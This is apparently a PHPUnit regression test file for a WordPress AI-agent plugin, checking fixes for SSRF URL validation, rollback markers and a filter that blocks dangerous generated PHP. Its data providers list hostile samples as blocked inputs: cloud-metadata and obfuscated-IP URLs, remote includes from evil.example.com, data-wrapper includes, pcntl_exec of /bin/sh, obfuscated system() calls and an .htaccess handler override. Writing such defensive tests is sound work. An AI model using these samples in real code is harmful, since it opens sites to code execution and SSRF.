<?php
/**
 * Regression tests for the QA report fixes.
 *
 * @package WP_AI_Agent
 */

declare(strict_types=1);

namespace CodeSaucer\WpAiAgent\Tests;

use CodeSaucer\WpAiAgent\AI\GeminiProvider;
use CodeSaucer\WpAiAgent\AI\StubProvider;
use CodeSaucer\WpAiAgent\Agent\AgentTools;
use CodeSaucer\WpAiAgent\Agent\ToolRegistry;
use CodeSaucer\WpAiAgent\Changes\OperationValidator;
use CodeSaucer\WpAiAgent\Changes\Pipeline;
use CodeSaucer\WpAiAgent\Features\ConflictDetector;
use CodeSaucer\WpAiAgent\Features\FeatureTools;
use CodeSaucer\WpAiAgent\Features\SiteScan;
use CodeSaucer\WpAiAgent\Features\WooHelper;
use CodeSaucer\WpAiAgent\Licensing\Clock;
use CodeSaucer\WpAiAgent\Settings\Settings;
use CodeSaucer\WpAiAgent\Support\Paths;
use CodeSaucer\WpAiAgent\Support\UrlGuard;
use CodeSaucer\WpAiAgent\UserException;

/**
 * One test (or a few) per QA bug.
 */
class BugfixRegressionTest extends PluginTestCase {

	private const SLUG = 'wpaa-bugfix';

	/**
	 * Filters added by a test, removed in tearDown.
	 *
	 * @var array<int, array{0: string, 1: callable}>
	 */
	private array $filters = array();

	/**
	 * Settings before the test.
	 *
	 * @var mixed
	 */
	private $settings_before;

	/**
	 * Save settings.
	 */
	protected function setUp(): void {
		parent::setUp();
		$this->settings_before = get_option( Settings::OPTION, array() );
	}

	/**
	 * Remove fixtures, filters, frozen time, and the marker.
	 */
	protected function tearDown(): void {
		foreach ( $this->filters as $filter ) {
			remove_filter( $filter[0], $filter[1], 10 );
		}
		$this->filters = array();
		Clock::freeze( null );
		update_option( Settings::OPTION, $this->settings_before, false );
		$this->remove_plugin( self::SLUG );
		$marker = WP_CONTENT_DIR . '/wp-ai-agent-data/active-changeset.json';
		if ( is_file( $marker ) ) {
			wp_delete_file( $marker );
		}
		parent::tearDown();
	}

	/**
	 * @param string   $hook Hook.
	 * @param callable $callback Callback.
	 * @param int      $args Accepted args.
	 */
	private function filter( string $hook, callable $callback, int $args = 1 ): void {
		add_filter( $hook, $callback, 10, $args );
		$this->filters[] = array( $hook, $callback );
	}

	/**
	 * Skip the live loopback; these tests are about what happens around it.
	 */
	private function pass_health_check(): void {
		$this->filter(
			'wp_ai_agent_pre_health_check',
			static function () {
				return array(
					'ok'     => true,
					'checks' => array(),
				);
			}
		);
	}

	/**
	 * Stage and approve a new plugin file.
	 *
	 * @param string $value Marker value in the file.
	 * @return array<string, mixed>
	 */
	private function apply_plugin( string $value ): array {
		$pipeline = new Pipeline();
		$staged   = $pipeline->stage(
			1,
			array(
				'title'      => 'TEST bugfix plugin',
				'rung'       => 'new_plugin',
				'operations' => array(
					array(
						'type'     => 'write_file',
						'path'     => 'plugins/' . self::SLUG . '/' . self::SLUG . '.php',
						'contents' => "<?php\n/**\n * Plugin Name: WPAA Bugfix\n */\n\nif ( ! defined( 'ABSPATH' ) ) {\n\texit;\n}\n\nfunction wpaa_bugfix_value() {\n\treturn '{$value}';\n}\n",
					),
				),
			)
		);
		return $pipeline->approve( (int) $staged['id'], 1 );
	}

	/**
	 * Fake HTTP response.
	 *
	 * @param int $code Status.
	 * @return array<string, mixed>
	 */
	private static function response( int $code ): array {
		return array(
			'headers'  => array(),
			'body'     => 'ok',
			'response' => array(
				'code'    => $code,
				'message' => 'OK',
			),
			'cookies'  => array(),
			'filename' => null,
		);
	}

	// Bug 1: opcache invalidation after writes.

	/**
	 * Approving a write_file change invalidates the written file.
	 */
	public function test_bug1_write_fires_file_written_action(): void {
		$this->pass_health_check();
		$written = array();
		$this->filter(
			'wp_ai_agent_file_written',
			static function ( $file ) use ( &$written ) {
				$written[] = $file;
			}
		);

		$result = $this->apply_plugin( 'one' );

		$this->assertFalse( $result['rolled_back'] );
		$this->assertContains( Paths::absolute( 'plugins/' . self::SLUG . '/' . self::SLUG . '.php' ), $written );
	}

	/**
	 * Restoring a snapshot invalidates restored and deleted files too.
	 */
	public function test_bug1_undo_fires_file_written_action(): void {
		$this->pass_health_check();
		$this->apply_plugin( 'one' );
		$written = array();
		$this->filter(
			'wp_ai_agent_file_written',
			static function ( $file ) use ( &$written ) {
				$written[] = $file;
			}
		);

		( new Pipeline() )->undo_latest( 1 );

		$this->assertContains( Paths::absolute( 'plugins/' . self::SLUG . '/' . self::SLUG . '.php' ), $written );
	}

	// Bug 2: the guard window.

	/**
	 * After a successful approve the marker stays, in the applied phase, until the window closes.
	 */
	public function test_bug2_marker_survives_success_and_expires(): void {
		$this->pass_health_check();
		$result = $this->apply_plugin( 'one' );
		$this->assertFalse( $result['rolled_back'] );

		$pipeline = new Pipeline();
		$marker   = $pipeline->active_state();
		$this->assertIsArray( $marker );
		$this->assertSame( 'applied', $marker['phase'] );
		$this->assertSame( (int) $result['id'], (int) $marker['change_set_id'] );
		$this->assertLessThanOrEqual( 5, abs( time() - (int) $marker['applied_at'] ) );

		Clock::freeze( time() + 10 );
		$pipeline->sync_guard();
		$this->assertIsArray( $pipeline->active_state(), 'The marker must stay open inside the window.' );

		Clock::freeze( time() + 200 );
		$pipeline->sync_guard();
		$this->assertNull( $pipeline->active_state() );
	}

	/**
	 * Undo clears the marker so the guard does not act on a deliberate rollback.
	 */
	public function test_bug2_undo_clears_marker(): void {
		$this->pass_health_check();
		$this->apply_plugin( 'one' );
		$pipeline = new Pipeline();
		$this->assertIsArray( $pipeline->active_state() );
		$pipeline->undo_latest( 1 );
		$this->assertNull( $pipeline->active_state() );
	}

	/**
	 * A failed health check clears the marker.
	 */
	public function test_bug2_rollback_clears_marker(): void {
		$this->filter(
			'wp_ai_agent_pre_health_check',
			static function () {
				return array(
					'ok'     => false,
					'checks' => array(),
				);
			}
		);
		$result = $this->apply_plugin( 'one' );
		$this->assertTrue( $result['rolled_back'] );
		$this->assertNull( ( new Pipeline() )->active_state() );
	}

	// Bug 3: Gemini schemas.

	/**
	 * No tool declaration encodes properties as a JSON list.
	 */
	public function test_bug3_gemini_declarations_have_object_properties(): void {
		$registry = new ToolRegistry();
		AgentTools::register( $registry );
		FeatureTools::register( $registry );
		$definitions = $registry->definitions();
		$this->assertNotEmpty( $definitions );

		$gemini = (string) wp_json_encode( GeminiProvider::declarations( $definitions ) );
		$this->assertStringNotContainsString( '"properties":[]', $gemini );
		$this->assertStringContainsString( '"properties":{}', $gemini );

		$generic = (string) wp_json_encode( $definitions );
		$this->assertStringNotContainsString( '"properties":[]', $generic );

		$nested = GeminiProvider::normalize_schema(
			array(
				'type'       => 'object',
				'properties' => array(
					'inner' => array(
						'type'       => 'object',
						'properties' => array(),
					),
				),
			)
		);
		$this->assertSame( '{"type":"object","properties":{"inner":{"type":"object","properties":{}}}}', wp_json_encode( $nested ) );
	}

	// Bug 4: block checkout.

	/**
	 * The demo plugin registers the field for the Checkout block and still passes the safety checks.
	 */
	public function test_bug4_checkout_plugin_supports_block_checkout(): void {
		$source = StubProvider::checkout_plugin();
		$this->assertStringContainsString( 'woocommerce_register_additional_checkout_field', $source );
		$this->assertStringContainsString( "'wpaa/delivery-note'", $source );
		$this->assertStringContainsString( "add_action(\n\t'woocommerce_init'", $source );
		$this->assertStringContainsString( 'woocommerce_checkout_fields', $source, 'Classic checkout hook must stay.' );
		$this->assertSame( array(), OperationValidator::php_violations( $source ) );

		$pipeline = new Pipeline();
		$staged   = $pipeline->stage(
			1,
			array(
				'title'      => 'TEST block checkout validation',
				'rung'       => 'companion_hooks',
				'operations' => array(
					array(
						'type'     => 'write_file',
						'path'     => 'plugins/' . Paths::COMPANION_SLUG . '/wp-ai-agent-custom.php',
						'contents' => $source,
					),
				),
			)
		);
		$this->assertSame( 'pending', $staged['status'] );
		$pipeline->reject( (int) $staged['id'], 1 );

		$this->assertIsBool( ( new WooHelper() )->checkout_uses_block() );
	}

	// Bug 5: loopback fallbacks for the conflict probe.

	/**
	 * When the public URL refuses connections, the probe retries 127.0.0.1 with the bisect header.
	 */
	public function test_bug5_probe_falls_back_to_loopback_ip(): void {
		$seen = array();
		$this->filter(
			'pre_http_request',
			static function ( $pre, $args, $url ) use ( &$seen ) {
				$seen[] = array(
					'url'     => $url,
					'headers' => $args['headers'] ?? array(),
				);
				if ( str_starts_with( (string) $url, 'http://127.0.0.1' ) ) {
					return self::response( 200 );
				}
				return new \WP_Error( 'http_request_failed', 'cURL error 7: Failed to connect to localhost port 8080' );
			},
			3
		);

		$result = ( new ConflictDetector() )->probe( array( 'hello.php' ) );

		$this->assertTrue( $result['ok'] );
		$this->assertSame( 200, $result['code'] );
		$this->assertCount( 2, $seen );
		$this->assertSame( home_url( '/' ), $seen[0]['url'] );
		foreach ( $seen as $attempt ) {
			$this->assertArrayHasKey( 'X-WPAA-Bisect', $attempt['headers'] );
			$this->assertSame( ConflictDetector::header_for( array( 'hello.php' ) ), $attempt['headers']['X-WPAA-Bisect'] );
		}
		$this->assertSame( (string) wp_parse_url( home_url(), PHP_URL_HOST ) . ( wp_parse_url( home_url(), PHP_URL_PORT ) ? ':' . wp_parse_url( home_url(), PHP_URL_PORT ) : '' ), $seen[1]['headers']['Host'] );
	}

	/**
	 * When every address fails the probe reports the error instead of passing.
	 */
	public function test_bug5_probe_reports_failure_when_all_fail(): void {
		$this->filter(
			'pre_http_request',
			static function () {
				return new \WP_Error( 'http_request_failed', 'down' );
			}
		);
		$result = ( new ConflictDetector() )->probe( array() );
		$this->assertFalse( $result['ok'] );
	}

	// Bug 6: URL validation.

	/**
	 * Data: endpoints that must be refused.
	 *
	 * @return array<string, array{0: string}>
	 */
	public function blocked_endpoints(): array {
		return array(
			'aws metadata'     => array( 'http://169.254.169.254/v1' ),
			'link-local'       => array( 'http://169.254.10.1:11434/v1' ),
			'not a url'        => array( 'not a url' ),
			'space in host'    => array( 'http://local host/v1' ),
			'credentials'      => array( 'http://user:pass@localhost:11434/v1' ),
			'ftp'              => array( 'ftp://localhost/v1' ),
			'no host'          => array( 'http:///v1' ),
			'bad port'         => array( 'http://localhost:99999/v1' ),
			'text port'        => array( 'http://localhost:abc/v1' ),
			'ipv6 link-local'  => array( 'http://[fe80::1]/v1' ),
			'aws ipv6'         => array( 'http://[fd00:ec2::254]/latest' ),
			'mapped metadata'  => array( 'http://[::ffff:169.254.169.254]/' ),
			'alibaba'          => array( 'http://100.100.100.200/latest' ),
			'gcp name'         => array( 'http://metadata.google.internal/computeMetadata/v1' ),
			'bare metadata'    => array( 'http://metadata/v1' ),
			'instance-data'    => array( 'http://instance-data/latest' ),
			'zero network'     => array( 'http://0.0.0.0:11434/v1' ),
			'decimal ip'       => array( 'http://2852039166/latest' ),
			'hex ip'           => array( 'http://0xa9fea9fe/latest' ),
			'javascript'       => array( 'javascript:alert(1)' ),
		);
	}

	/**
	 * @dataProvider blocked_endpoints
	 *
	 * @param string $url URL.
	 */
	public function test_bug6_blocked_custom_endpoints( string $url ): void {
		try {
			Settings::update( array( 'custom_base_url' => $url ) );
			$this->fail( 'Accepted ' . $url );
		} catch ( UserException $e ) {
			$this->assertNotSame( '', $e->getMessage() );
		}
		$stored = get_option( Settings::OPTION, array() );
		$before = is_array( $this->settings_before ) ? (string) ( $this->settings_before['custom_base_url'] ?? '' ) : '';
		$this->assertSame( $before, is_array( $stored ) ? (string) ( $stored['custom_base_url'] ?? '' ) : '' );
	}

	/**
	 * LAN, localhost, and Docker host endpoints stay allowed for local model servers.
	 */
	public function test_bug6_local_endpoints_allowed(): void {
		foreach (
			array(
				'http://localhost:11434/v1/'          => 'http://localhost:11434/v1',
				'http://127.0.0.1:11434/v1'           => 'http://127.0.0.1:11434/v1',
				'http://192.168.1.20:11434/v1'        => 'http://192.168.1.20:11434/v1',
				'http://10.0.0.5/v1'                  => 'http://10.0.0.5/v1',
				'http://host.docker.internal:11434/v1' => 'http://host.docker.internal:11434/v1',
				'http://[::1]:11434/v1'               => 'http://[::1]:11434/v1',
				'https://openrouter.ai/api/v1'        => 'https://openrouter.ai/api/v1',
			) as $input => $expected
		) {
			Settings::update( array( 'custom_base_url' => $input ) );
			$this->assertSame( $expected, Settings::all()['custom_base_url'], $input );
		}
		Settings::update( array( 'custom_base_url' => '' ) );
		$this->assertSame( '', Settings::all()['custom_base_url'] );
	}

	/**
	 * A blocked endpoint stored by an older version is not used.
	 */
	public function test_bug6_stored_blocked_endpoint_is_not_used(): void {
		$settings                    = Settings::all();
		$settings['custom_base_url'] = 'http://169.254.169.254/v1';
		update_option( Settings::OPTION, $settings, false );
		$this->assertSame( '', Settings::custom_base_url() );

		$settings['custom_base_url'] = 'http://localhost:11434/v1';
		update_option( Settings::OPTION, $settings, false );
		$this->assertSame( 'http://localhost:11434/v1', Settings::custom_base_url() );
	}

	/**
	 * Health paths: relative, or on this site's host only.
	 */
	public function test_bug6_health_paths(): void {
		$site = home_url( '/cart/' );
		Settings::update( array( 'health_paths' => "/shop/\n" . $site ) );
		$this->assertSame( array( '/shop/', $site ), Settings::health_paths() );

		foreach ( array( 'http://evil.example.com/', '//evil.example.com/x', '/a b', 'https://169.254.169.254/', 'shop', 'javascript:alert(1)', "/x\\y" ) as $bad ) {
			try {
				Settings::update( array( 'health_paths' => array( $bad ) ) );
				$this->fail( 'Accepted health path ' . $bad );
			} catch ( UserException $e ) {
				$this->assertNotSame( '', $e->getMessage() );
			}
		}
		$this->assertSame( array( '/shop/', $site ), Settings::health_paths() );
	}

	/**
	 * The guard helpers directly.
	 */
	public function test_bug6_url_guard_helpers(): void {
		$this->assertTrue( UrlGuard::ip_blocked( '169.254.169.254' ) );
		$this->assertTrue( UrlGuard::ip_blocked( '0.1.2.3' ) );
		$this->assertTrue( UrlGuard::ip_blocked( 'fe80::abcd' ) );
		$this->assertFalse( UrlGuard::ip_blocked( '127.0.0.1' ) );
		$this->assertFalse( UrlGuard::ip_blocked( '192.168.0.10' ) );
		$this->assertFalse( UrlGuard::ip_blocked( '::1' ) );
		$this->assertNull( UrlGuard::parse( 'http://exa mple.com/' ) );
		$this->assertSame( 'example.com', UrlGuard::parse( 'https://example.com:8443/v1' )['host'] );
	}

	// Bug 7: report period.

	/**
	 * Unknown periods are a 400, not month totals.
	 */
	public function test_bug7_report_period_validation(): void {
		$this->assertSame( 'month', WooHelper::normalize_period( '' ) );
		$this->assertSame( 'year', WooHelper::normalize_period( 'year' ) );
		$this->assertSame( 'today', WooHelper::normalize_period( 'today' ) );
		try {
			WooHelper::normalize_period( 'bogus' );
			$this->fail( 'bogus period accepted' );
		} catch ( UserException $e ) {
			$this->assertStringContainsString( 'year', $e->getMessage() );
		}

		$request = new \WP_REST_Request( 'GET', '/wp-ai-agent/v1/woo/report' );
		$request->set_param( 'period', 'bogus' );
		$this->assertSame( 400, rest_do_request( $request )->get_status() );

		if ( ( new WooHelper() )->available() ) {
			$request = new \WP_REST_Request( 'GET', '/wp-ai-agent/v1/woo/report' );
			$request->set_param( 'period', 'year' );
			$response = rest_do_request( $request );
			$this->assertSame( 200, $response->get_status() );
			$this->assertSame( 'year', $response->get_data()['period'] );

			$response = rest_do_request( new \WP_REST_Request( 'GET', '/wp-ai-agent/v1/woo/report' ) );
			$this->assertSame( 200, $response->get_status() );
			$this->assertSame( 'month', $response->get_data()['period'] );
		}
	}

	// Bug 8: generated-PHP filter.

	/**
	 * Data: PHP that must be refused.
	 *
	 * @return array<string, array{0: string}>
	 */
	public function dangerous_php(): array {
		return array(
			'variable function'      => array( "\$f = 'sys' . 'tem';\n\$f( 'id' );" ),
			'variable method'        => array( "\$m = 'run';\n\$obj->\$m( 'id' );" ),
			'static variable method' => array( "Foo::\$m( 'id' );" ),
			'array callable'         => array( "\$a = array( 'x' );\n\$a[0]( 'id' );" ),
			'call_user_func'         => array( "call_user_func( 'phpinfo' );" ),
			'call_user_func_array'   => array( "call_user_func_array( 'phpinfo', array() );" ),
			'forward_static_call'    => array( "forward_static_call( array( 'A', 'b' ) );" ),
			'callback string'        => array( "add_action( 'init', 'system' );" ),
			'concat callback'        => array( "array_map( 'sys' . 'tem', array( 'id' ) );" ),
			'qualified string'       => array( "add_action( 'init', '\\\\shell_exec' );" ),
			'remote include'         => array( "include 'http://evil.example.com/x.php';" ),
			'remote require'         => array( "require_once( 'https://evil.example.com/x.php' );" ),
			'data wrapper'           => array( "include 'data://text/plain;base64,PD9waHA=';" ),
			'fully qualified call'   => array( "\\system( 'id' );" ),
			'pcntl_exec'             => array( "pcntl_exec( '/bin/sh' );" ),
			'dl'                     => array( "dl( 'x.so' );" ),
			'popen'                  => array( "popen( 'id', 'r' );" ),
			'eval'                   => array( "eval( 'return 1;' );" ),
			'iife'                   => array( "( function () { return 1; } )();" ),
		);
	}

	/**
	 * @dataProvider dangerous_php
	 *
	 * @param string $body PHP body.
	 */
	public function test_bug8_dangerous_php_is_rejected( string $body ): void {
		$source = "<?php\n/**\n * Plugin Name: WPAA Bugfix\n */\n\nif ( ! defined( 'ABSPATH' ) ) {\n\texit;\n}\n\n" . $body . "\n";
		$this->expectException( UserException::class );
		( new Pipeline() )->stage(
			1,
			array(
				'title'      => 'TEST dangerous php',
				'rung'       => 'new_plugin',
				'operations' => array(
					array(
						'type'     => 'write_file',
						'path'     => 'plugins/' . self::SLUG . '/' . self::SLUG . '.php',
						'contents' => $source,
					),
				),
			)
		);
	}

	/**
	 * The bypass from the QA report specifically.
	 */
	public function test_bug8_variable_function_bypass(): void {
		$violations = OperationValidator::php_violations( "<?php\n\$f='sys'.'tem'; \$f('id');\n" );
		$this->assertContains( 'variable-call', $violations );
	}

	/**
	 * The shipped plugins and ordinary WordPress code still pass.
	 */
	public function test_bug8_stub_plugins_and_normal_code_pass(): void {
		$this->assertSame( array(), OperationValidator::php_violations( StubProvider::checkout_plugin() ) );
		$this->assertSame( array(), OperationValidator::php_violations( StubProvider::fatal_plugin() ) );
		$this->assertSame( array(), OperationValidator::php_violations( ( new SiteScan() )->xmlrpc_plugin() ) );

		$normal = <<<'PHP'
<?php
declare(strict_types=1);
if ( ! defined( 'ABSPATH' ) ) {
	exit;
}
add_action(
	'woocommerce_checkout_create_order',
	static function ( $order ) use ( $label ) {
		if ( ! isset( $_POST['x'] ) || empty( $_POST['x'] ) ) {
			return;
		}
		$note = (string) ( sanitize_text_field( wp_unslash( $_POST['x'] ) ) ?? '' );
		$order->update_meta_data( '_x', $note );
		$order?->save();
		$class = 'WC_Order';
		$copy  = new $class( 1 );
		$items = array_map( 'absint', array( '1' ) );
		foreach ( $items as $item ) {
			printf( '%s', esc_html( (string) $item ) );
		}
		WC()->session->set( 'x', true );
		$s = __( 'System', 'x' ) . 'execution';
	}
);
( new ArrayObject() )->count();
PHP;
		$violations = OperationValidator::php_violations( $normal );
		// "System" as a label is a callback-name false positive only when it exactly equals a blocked function.
		$this->assertSame( array( 'string:system' ), $violations );
		$this->assertSame( array(), OperationValidator::php_violations( str_replace( "'System'", "'System status'", $normal ) ) );
	}

	/**
	 * Data: file paths that must be refused.
	 *
	 * @return array<string, array{0: string}>
	 */
	public function refused_paths(): array {
		return array(
			'htaccess'   => array( 'plugins/wp-ai-agent-custom/.htaccess' ),
			'user.ini'   => array( 'plugins/wp-ai-agent-custom/.user.ini' ),
			'dot folder' => array( 'plugins/wp-ai-agent-custom/.hidden/x.php' ),
			'phtml'      => array( 'plugins/wp-ai-agent-custom/x.phtml' ),
			'phar'       => array( 'plugins/wp-ai-agent-custom/x.phar' ),
			'sh'         => array( 'plugins/wp-ai-agent-custom/x.sh' ),
			'php5'       => array( 'plugins/wp-ai-agent-custom/x.php5' ),
			'no ext'     => array( 'plugins/wp-ai-agent-custom/Makefile' ),
		);
	}

	/**
	 * @dataProvider refused_paths
	 *
	 * @param string $path Path.
	 */
	public function test_bug8_dotfiles_and_extensions_refused( string $path ): void {
		$this->expectException( UserException::class );
		( new Pipeline() )->stage(
			1,
			array(
				'title'      => 'TEST refused path',
				'rung'       => 'companion_hooks',
				'operations' => array(
					array(
						'type'     => 'write_file',
						'path'     => $path,
						'contents' => "AddHandler application/x-httpd-php .txt\n",
					),
				),
			)
		);
	}

	/**
	 * Patching or rewriting a dot-file in a third-party plugin is refused too.
	 */
	public function test_bug8_replace_and_rewrite_refuse_dotfiles(): void {
		foreach ( array( 'replace_in_file', 'rewrite_file' ) as $type ) {
			try {
				( new Pipeline() )->stage(
					1,
					array(
						'title'      => 'TEST refused patch',
						'rung'       => 'third_party_patch',
						'operations' => array(
							array(
								'type'     => $type,
								'path'     => 'plugins/akismet/.htaccess',
								'find'     => 'a',
								'replace'  => 'b',
								'contents' => 'x',
							),
						),
					)
				);
				$this->fail( $type . ' accepted a dot-file' );
			} catch ( UserException $e ) {
				$this->assertStringContainsString( 'dot', $e->getMessage() );
			}
		}
		$this->assertSame( 'plugins/x/readme.txt', OperationValidator::assert_file_type( 'plugins/x/readme.txt' ) );
	}
}
